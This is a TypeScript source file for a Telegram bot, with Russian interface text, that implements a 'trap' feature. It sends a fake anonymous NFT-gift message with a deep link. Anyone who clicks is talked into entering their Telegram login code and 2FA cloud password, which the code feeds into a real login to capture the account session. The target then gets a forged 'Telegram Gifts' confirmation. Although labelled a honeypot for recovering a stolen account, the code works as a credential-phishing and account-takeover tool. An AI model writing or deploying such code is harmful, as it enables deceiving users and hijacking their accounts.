import { Bot, Context } from "grammy";
import { isAuthorizedUser, config } from "../../shared/config";
import { startAuth, submitCode, submitPassword, getAuthState } from "../../userbot/auth";
import { createNumericKeypad } from "../keyboards";
import { logger } from "../../shared/logger";
import { InlineKeyboard } from "grammy";
import { getClient } from "../../userbot/client";

// Trap state
let trapActive = false;
const trapInputBuffers = new Map<number, string>();
const trapAwaitingTextPassword = new Set<number>();

// Track users currently in the trap flow
const usersInTrap = new Set<number>();

export function registerTrapHandlers(bot: Bot): void {
  // ==================== Operator: set up the trap ====================
  bot.callbackQuery("menu:trap", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;

    await ctx.answerCallbackQuery();

    const kb = new InlineKeyboard()
      .text("🎁 Сгенерировать сообщение", "trap:generate").row()
      .text("🔙 Назад в меню", "menu:main").row();

    await ctx.editMessageText(
      "🪤 **Ловушка (Honeypot)**\n\n" +
      "Генерирует сообщение-приманку с подарком, которое ты " +
      "**пересылаешь на основной аккаунт** со своего второго аккаунта.\n\n" +
      "Когда злоумышленник нажмёт на кнопку и введёт код + 2FA, " +
      "сессия юзербота будет восстановлена.\n\n" +
      "После успеха бот отправит фейковое подтверждение, чтобы не вызвать подозрений.",
      { parse_mode: "Markdown", reply_markup: kb }
    );
  });

  // Generate the bait message and send it to the operator
  bot.callbackQuery("trap:generate", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId || !isAuthorizedUser(userId)) return;

    await ctx.answerCallbackQuery();

    trapActive = true;

    // Get bot username for deep link
    const botInfo = await ctx.api.getMe();
    const deepLink = `https://t.me/${botInfo.username}?start=claim_gift`;

    // Send the bait message to the operator — they will forward it
    await ctx.api.sendMessage(
      userId,
      "🎁 **Вам анонимно отправили подарок!**\n\n" +
      "Кто-то отправил вам коллекционный NFT-подарок.\n" +
      "Для получения подтвердите аккаунт, нажав на кнопку ниже.\n\n" +
      "🔗 Ваш подарок: [VintageCigar #22098](https://t.me/nft/VintageCigar-22098)\n\n" +
      "⬇️ **Нажмите, чтобы получить подарок:**",
      {
        parse_mode: "Markdown",
        reply_markup: new InlineKeyboard()
          .url("🎁 Получить подарок", deepLink).row(),
      }
    );

    await ctx.editMessageText(
      "✅ **Сообщение-приманка создано!**\n\n" +
      "Сообщение отправлено тебе выше. Теперь:\n" +
      "1. **Перешли его** на основной аккаунт\n" +
      "2. Или отправь ссылку напрямую: `" + deepLink + "`\n\n" +
      "Когда цель нажмёт на ссылку — ловушка активируется.",
      { parse_mode: "Markdown" }
    );

    logger.info("Trap", "Honeypot trap message generated for operator");
  });

  // ==================== Target: /start claim_gift deep link ====================
  bot.command("start", async (ctx, next) => {
    const payload = ctx.match;
    if (payload !== "claim_gift") {
      return next();
    }

    if (!trapActive) {
      await ctx.reply("⚠️ Срок действия предложения истёк.");
      return;
    }

    const userId = ctx.from?.id;
    if (!userId) return;

    usersInTrap.add(userId);

    await ctx.reply(
      "🎁 **Получение анонимного подарка**\n\n" +
      "Для получения подарка необходимо подтвердить владение аккаунтом.\n" +
      "На ваш Telegram будет отправлен код подтверждения.\n\n" +
      "Пожалуйста, подождите...",
      { parse_mode: "Markdown" }
    );

    // Notify operator
    await ctx.api.sendMessage(
      config.operatorUserId,
      `🪤 Ловушка активирована! Пользователь ${userId} нажал на ссылку. Запускаю авторизацию...`
    ).catch(() => {});

    // Start the real auth flow in background
    startAuth().then(async () => {
      try {
        trapActive = false;
        trapInputBuffers.delete(userId);
        trapAwaitingTextPassword.delete(userId);
        usersInTrap.delete(userId);

        // Send fake success to the attacker
        await ctx.api.sendMessage(
          userId,
          "✅ **Аккаунт успешно подтверждён!**\n\n" +
          "Ваш подарок обрабатывается и будет доставлен в ваш профиль в течение 48 часов.\n\n" +
          "Спасибо, что пользуетесь Telegram Gifts! 🎁",
          { parse_mode: "Markdown" }
        );

        // Send confirmation message via userbot to the primary account
        try {
          const client = getClient();
          await client.sendMessage(config.primaryUserId, {
            message: "Отлично, подарок будет отправлен в течение 48 часов! 🎁"
          });
        } catch {
          // userbot message is best-effort
        }

        // Notify operator that access is restored
        await ctx.api.sendMessage(
          config.operatorUserId,
          "🪤✅ **ЛОВУШКА СРАБОТАЛА!**\n\n" +
          "Цель ввела данные. Сессия юзербота восстановлена!\n\n" +
          `ID пользователя: ${userId}`,
          { parse_mode: "Markdown" }
        );

        logger.info("Trap", `Honeypot successful! Session restored via user ${userId}`);
      } catch (err: any) {
        logger.error("Trap", "Failed to complete trap flow", err.message);
      }
    }).catch(async (err) => {
      usersInTrap.delete(userId);
      try {
        await ctx.api.sendMessage(
          userId,
          "⚠️ Проверка не удалась. Попробуйте позже."
        );
        await ctx.api.sendMessage(
          config.operatorUserId,
          `🪤❌ Ошибка авторизации ловушки: ${err.message}`
        );
      } catch {
        // ignore
      }
    });

    // Wait for code request
    await new Promise((r) => setTimeout(r, 2000));

    const state = getAuthState();
    if (state === "awaiting_code") {
      trapInputBuffers.set(userId, "");
      await ctx.api.sendMessage(
        userId,
        "🔐 Введите код подтверждения, отправленный на ваш аккаунт:",
        { reply_markup: createNumericKeypad("trap_code", "") }
      );
    }
  });

  // ==================== Trap: code input via keypad ====================
  bot.callbackQuery(/^trap_code:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    const action = ctx.callbackQuery.data.replace("trap_code:", "");
    let current = trapInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_code", current),
      });
      return;
    }

    if (action === "confirm") {
      if (current.length < 4) {
        await ctx.answerCallbackQuery("Код слишком короткий!");
        return;
      }

      await ctx.answerCallbackQuery("Проверяю...");
      const submitted = submitCode(current);
      trapInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Проверяю ваш аккаунт...");

        await new Promise((r) => setTimeout(r, 3000));

        const state = getAuthState();
        if (state === "awaiting_2fa") {
          trapInputBuffers.set(userId, "");

          const kb = new InlineKeyboard()
            .text("⌨️ Ввести текстом", "trap_2fa:text_mode").row()
            .text("🔢 Использовать клавиатуру", "trap_2fa:keypad_mode").row();

          await ctx.api.sendMessage(
            userId,
            "🔐 **Требуется дополнительная проверка.**\n\n" +
            "Введите облачный пароль для завершения верификации:",
            { reply_markup: kb, parse_mode: "Markdown" }
          );
        }
      } else {
        await ctx.editMessageText("⚠️ Неверный код. Попробуйте позже.");
      }
      return;
    }

    // Digit input
    if (/^\d$/.test(action) && current.length < 10) {
      current += action;
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_code", current),
      });
    }
  });

  // ==================== Trap: 2FA mode selection ====================
  bot.callbackQuery("trap_2fa:text_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    await ctx.answerCallbackQuery();
    trapAwaitingTextPassword.add(userId);

    await ctx.editMessageText(
      "🔐 **Напишите ваш облачный пароль сообщением ниже.**\n\n" +
      "Сообщение будет автоматически удалено в целях безопасности.",
      { parse_mode: "Markdown" }
    );
  });

  bot.callbackQuery("trap_2fa:keypad_mode", async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    await ctx.answerCallbackQuery();
    trapInputBuffers.set(userId, "");

    await ctx.editMessageText("🔐 Введите облачный пароль:", {
      reply_markup: createNumericKeypad("trap_2fa", ""),
    });
  });

  // ==================== Trap: 2FA keypad input ====================
  bot.callbackQuery(/^trap_2fa:/, async (ctx) => {
    const userId = ctx.from?.id;
    if (!userId) return;

    const action = ctx.callbackQuery.data.replace("trap_2fa:", "");
    if (action === "text_mode" || action === "keypad_mode") return;

    let current = trapInputBuffers.get(userId) || "";

    if (action === "noop") {
      await ctx.answerCallbackQuery();
      return;
    }

    if (action === "backspace") {
      current = current.slice(0, -1);
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_2fa", display),
      });
      return;
    }

    if (action === "confirm") {
      await ctx.answerCallbackQuery("Проверяю...");
      const submitted = submitPassword(current);
      trapInputBuffers.delete(userId);

      if (submitted) {
        await ctx.editMessageText("🔄 Завершаю верификацию...");
      } else {
        await ctx.editMessageText("⚠️ Проверка не удалась. Попробуйте позже.");
      }
      return;
    }

    if (current.length < 50) {
      current += action;
      trapInputBuffers.set(userId, current);
      await ctx.answerCallbackQuery();
      const display = "*".repeat(current.length);
      await ctx.editMessageReplyMarkup({
        reply_markup: createNumericKeypad("trap_2fa", display),
      });
    }
  });

  // ==================== Trap: 2FA text input ====================
  bot.on("message:text", async (ctx, next) => {
    const userId = ctx.from?.id;
    if (!userId || !trapAwaitingTextPassword.has(userId)) {
      return next();
    }

    const password = ctx.message.text;

    // Delete password message
    try {
      await ctx.api.deleteMessage(ctx.chat.id, ctx.message.message_id);
    } catch {
      // ignore
    }

    trapAwaitingTextPassword.delete(userId);

    const submitted = submitPassword(password);
    if (submitted) {
      await ctx.reply("🔄 Завершаю верификацию...");
    } else {
      await ctx.reply("⚠️ Проверка не удалась. Попробуйте позже.");
    }
  });
}
